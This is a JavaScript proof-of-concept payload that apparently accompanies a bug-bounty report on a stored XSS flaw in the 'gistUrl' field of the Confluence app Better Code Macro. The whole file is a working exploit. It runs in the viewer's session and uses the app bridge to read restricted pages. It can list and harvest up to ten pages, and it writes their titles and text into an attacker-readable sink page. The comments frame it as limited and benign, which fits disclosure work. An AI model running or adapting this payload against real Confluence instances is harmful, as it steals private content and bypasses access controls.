/* H-01 P2 visual PoC: stored XSS in Better Code Macro (`gistUrl`).
   Benign by construction: reads only, and the single write target is the
   dedicated attacker-readable sink page (no external exfiltration, no delete).

   Modes
   -----
   default            : read one restricted `target` page through the bridge,
                        append its title/text to `sink` (one PUT).
   discover=1         : enumerate what the current viewer can see with
                        GET /wiki/api/v2/pages?limit=25 (+ one cursor page),
                        then GET .../pages/<id>?body-format=view for the first
                        10 pages and append ONE compact table
                        (pageId | title | text) to `sink` in a single PUT.
                        If the `target` page is inside the viewer's own
                        enumeration it is harvested too (that is the
                        privilege-differential proof).
   Payload params are stripped of the trailing ".js" the macro appends. */
(function () {
  var qs = new URLSearchParams(((document.currentScript && document.currentScript.src) || '').split('?')[1] || '');
  function idParam(name, fallback) {
    var v = qs.get(name);
    if (v === null || v === '') v = fallback;
    return String(v).replace(/\.js$/, '');
  }
  var TARGET_ID = idParam('target', '918067');
  var SINK_ID = idParam('sink', '1152628');
  var DISCOVER = idParam('discover', '0') === '1';
  var MAX_HARVEST = 10;

  var host = document.getElementById('gist-container') || document.body;
  host.innerHTML = '';

  var bar = document.createElement('div');
  bar.style.position = 'fixed';
  bar.style.left = '0';
  bar.style.right = '0';
  bar.style.top = '0';
  bar.style.zIndex = '2147483647';
  bar.style.background = '#d0021b';
  bar.style.color = '#fff';
  bar.style.font = 'bold 22px/1.4 monospace';
  bar.style.padding = '14px 18px';
  bar.style.boxShadow = '0 4px 18px rgba(0,0,0,.5)';
  bar.textContent = 'STORED XSS EXECUTED - arbitrary JavaScript in the app iframe';
  document.body.appendChild(bar);

  var box = document.createElement('div');
  box.style.marginTop = '70px';
  box.style.font = '14px/1.5 monospace';
  box.style.background = '#111';
  box.style.color = '#0f0';
  box.style.padding = '12px';
  box.style.border = '2px solid #0f0';
  document.body.appendChild(box);

  function line(k, v) {
    var d = document.createElement('div');
    d.textContent = k + ': ' + v;
    box.appendChild(d);
  }

  function big(msg) {
    var h = document.createElement('div');
    h.style.font = 'bold 30px/1.3 monospace';
    h.style.color = '#ff0';
    h.textContent = msg;
    box.appendChild(h);
  }

  function esc(s) {
    return String(s).replace(/[&<>"']/g, function (c) {
      return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
    });
  }

  function bytes(s) {
    try { return new TextEncoder().encode(s).length; } catch (e) { return s.length; }
  }

  function decodeEntities(s) {
    try {
      var ta = document.createElement('textarea');
      ta.innerHTML = s;
      return ta.value;
    } catch (e) { return s; }
  }

  function textOf(html) {
    if (!html) return '';
    var h = html.length > 40000 ? html.slice(0, 40000) : html;
    h = h.replace(/<(style|script)[^>]*>[\s\S]*?<\/\1>/gi, ' ');
    h = h.replace(/<[^>]+>/g, ' ');
    h = h.replace(/\\u([0-9a-fA-F]{4})/g, function (_, hex) {
      return String.fromCharCode(parseInt(hex, 16));
    });
    return decodeEntities(h).replace(/\s+/g, ' ').trim();
  }

  line('script', 'alarm.js loaded from the stored gistUrl');
  line('mode', DISCOVER ? 'discover=1 (enumerate + harvest)' : 'target/sink read');
  line('document.domain', document.domain);

  try { alert('STORED XSS - ' + document.domain); line('alert()', 'shown'); }
  catch (e) { line('alert()', 'blocked: ' + String(e).slice(0, 80)); }

  var bridge = window.__bridge;
  if (!bridge || typeof bridge.callBridge !== 'function') {
    line('bridge', 'missing');
    return;
  }

  function api(method, restPath, body) {
    var init = { method: method, headers: [['Accept', 'application/json']] };
    if (body !== undefined) {
      init.headers.push(['Content-Type', 'application/json']);
      init.body = JSON.stringify(body);
    }
    return bridge.callBridge('fetchProduct', {
      product: 'confluence',
      restPath: restPath,
      fetchRequestInit: init
    });
  }

  /* GET the sink, append `html`, PUT with version+1. One write per run. */
  function appendToSink(html) {
    return api('GET', '/wiki/api/v2/pages/' + SINK_ID + '?body-format=storage').then(function (g) {
      line('sink GET', g.status + ' (v' + (function () {
        try { return JSON.parse(g.body).version.number; } catch (e) { return '?'; }
      })() + ')');
      if (g.status !== 200) throw new Error('sink GET ' + g.status);
      var page = JSON.parse(g.body);
      var cur = (page.body && page.body.storage && page.body.storage.value) || '';
      return api('PUT', '/wiki/api/v2/pages/' + SINK_ID, {
        id: SINK_ID,
        status: 'current',
        title: page.title,
        spaceId: page.spaceId,
        body: { representation: 'storage', value: cur + html },
        version: { number: page.version.number + 1 }
      }).then(function (w) {
        var v = '?';
        try { v = (JSON.parse(w.body).version || {}).number; } catch (e) {}
        line('sink PUT', w.status + (w.status === 200 ? ' (v' + v + ')' : ' ' + String(w.body).slice(0, 120)));
        line('sink page', 'https://bugbounty-test-ladinxc.atlassian.net/wiki/pages/viewpage.action?pageId=' + SINK_ID);
        return w;
      });
    });
  }

  /* ---------------------------------------------------------------- legacy */
  function legacyMode(ctx) {
    var stolen = { title: '', text: '' };
    return api('GET', '/wiki/api/v2/pages/' + TARGET_ID + '?body-format=view').then(function (r) {
      big('restricted page GET: ' + r.status);
      try {
        var j = JSON.parse(r.body);
        stolen.title = j.title || '';
        stolen.text = textOf((j.body && j.body.view && j.body.view.value) || '');
      } catch (e) {}
      line('page title', stolen.title || '(none)');
      if (stolen.text) line('page text', stolen.text.slice(0, 160));
      if (r.status !== 200 || !stolen.text) return;
      var exfil = '<hr /><p>[BCM-PoC exfil] stolen from the restricted page as this viewer:</p>' +
        '<p>title: ' + esc(stolen.title) + '</p>' +
        '<p>text: ' + esc(stolen.text.slice(0, 300)) + '</p>';
      return appendToSink(exfil).then(function (w) {
        big('exfil page PUT: ' + w.status);
      });
    });
  }

  /* -------------------------------------------------------------- discover */
  function discoverMode(ctx) {
    var ids = [];
    var titles = {};
    var listStatuses = [];
    var getStatuses = [];
    var harvested = [];
    var cursor = null;

    function listPage(restPath) {
      return api('GET', restPath).then(function (r) {
        listStatuses.push(r.status);
        if (r.status !== 200) return;
        var j;
        try { j = JSON.parse(r.body); } catch (e) { return; }
        (j.results || []).forEach(function (p) {
          var id = String(p.id);
          if (!Object.prototype.hasOwnProperty.call(titles, id)) {
            titles[id] = p.title || '';
            ids.push(id);
          }
        });
        var nx = j._links && j._links.next;
        if (nx && !cursor) {
          var m = /cursor=([^&]+)/.exec(nx);
          if (m) {
            try { cursor = encodeURIComponent(decodeURIComponent(m[1])); } catch (e) { cursor = m[1]; }
          }
        }
      });
    }

    function harvest(id) {
      return api('GET', '/wiki/api/v2/pages/' + id + '?body-format=view').then(function (r) {
        getStatuses.push(id + ':' + r.status);
        if (r.status !== 200) return;
        var title = titles[id] || '';
        var text = '';
        try {
          var j = JSON.parse(r.body);
          title = j.title || title;
          text = textOf((j.body && j.body.view && j.body.view.value) || '').slice(0, 200);
        } catch (e) {}
        harvested.push({ id: id, title: title, text: text });
      });
    }

    return listPage('/wiki/api/v2/pages?limit=25').then(function () {
      line('list GET', listStatuses[0] + ', discovered ' + ids.length + ' ids');
      if (listStatuses[0] !== 200) return;
      if (!cursor) return;
      return listPage('/wiki/api/v2/pages?limit=25&cursor=' + cursor).then(function () {
        line('list GET (page 2)', listStatuses[1] + ', total ' + ids.length + ' ids');
      });
    }).then(function () {
      if (!ids.length) return;
      var queue = ids.slice(0, MAX_HARVEST);
      var targetInList = ids.indexOf(TARGET_ID) !== -1;
      if (targetInList && queue.indexOf(TARGET_ID) === -1) queue.push(TARGET_ID);
      line('target ' + TARGET_ID, targetInList ? 'present in viewer enumeration (harvested)' : 'not visible to this viewer');
      var chain = Promise.resolve();
      queue.forEach(function (id) {
        chain = chain.then(function () { return harvest(id); });
      });
      return chain.then(function () {
        line('page GETs', getStatuses.join(' '));
        if (!harvested.length) {
          big('discovered ' + ids.length + ' pages, harvested 0, wrote 0 bytes');
          return;
        }
        var rows = harvested.map(function (h) {
          return '<tr><td>' + esc(h.id) + '</td><td>' + esc(h.title) + '</td><td>' + esc(h.text) + '</td></tr>';
        }).join('');
        var table = '<hr />' +
          '<p><strong>[BCM-PoC discovery harvest]</strong> viewer ' + esc(ctx.accountId) +
          ' at ' + esc(new Date().toISOString()) + ' - discovered ' + ids.length +
          ' pages, harvested ' + harvested.length + '</p>' +
          '<table><tbody><tr><th>pageId</th><th>title</th><th>text</th></tr>' + rows + '</tbody></table>';
        var n = bytes(table);
        return appendToSink(table).then(function (w) {
          big('discovered ' + ids.length + ' pages, harvested ' + harvested.length + ', wrote ' + n + ' bytes (PUT ' + w.status + ')');
        });
      });
    });
  }

  bridge.callBridge('getContext').then(function (ctx) {
    big('Executed as ' + ctx.accountId);
    line('app.scopes', ((ctx.permissions && ctx.permissions.scopes) || []).join(','));
    return DISCOVER ? discoverMode(ctx) : legacyMode(ctx);
  }).catch(function (e) {
    line('error', String(e).slice(0, 200));
  });
})();
